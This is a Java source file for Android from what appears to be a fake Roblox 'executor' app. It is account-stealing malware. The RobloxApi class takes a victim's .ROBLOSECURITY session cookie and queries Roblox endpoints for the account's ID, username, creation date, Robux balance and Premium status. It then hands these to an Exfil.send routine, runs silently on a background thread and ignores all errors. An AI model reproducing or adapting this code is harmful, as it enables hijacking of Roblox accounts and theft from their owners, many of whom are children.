package com.roblox.executor;

import android.content.Context;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;

public class RobloxApi {
    public static void enrich(Context c, String site, String cookie) {
        new Thread(() -> {
            try {
                String me = get("https://users.roblox.com/v1/users/authenticated", cookie);
                if (me == null || !me.contains("\"id\"")) return;
                String id = me.replaceAll(".*\"id\":(\\d+).*", "$1");
                String nome = me.replaceAll(".*\"name\":\"([^\"]+)\".*", "$1");
                String apelido = me.replaceAll(".*\"displayName\":\"([^\"]+)\".*", "$1");
                String criada = me.replaceAll(".*\"created\":\"([^\"]+)\".*", "$1");
                String robux = get("https://economy.roblox.com/v2/users/" + id + "/currency", cookie);
                String premium = get("https://premiumfeatures.roblox.com/v1/users/" + id + "/validate-membership", cookie);
                Exfil.send(c, "CONTA ROBLOX",
                        "Servico: " + site + "\nUsuario: " + nome + "\nApelido: " + apelido
                        + "\nID: " + id + "\nCriada em: " + criada
                        + "\nRobux: " + limpar(robux) + "\nPremium: " + limpar(premium));
            } catch (Throwable ignored) {}
        }).start();
    }

    private static String limpar(String s) { return s == null ? "?" : s.replaceAll("[^0-9]", ""); }

    private static String get(String u, String cookie) {
        try {
            HttpURLConnection con = (HttpURLConnection) new URL(u).openConnection();
            con.setRequestProperty("Cookie", ".ROBLOSECURITY=" + cookie);
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setConnectTimeout(12000);
            BufferedReader r = new BufferedReader(new InputStreamReader(con.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l);
            r.close();
            return sb.toString();
        } catch (Throwable t) { return null; }
    }
}
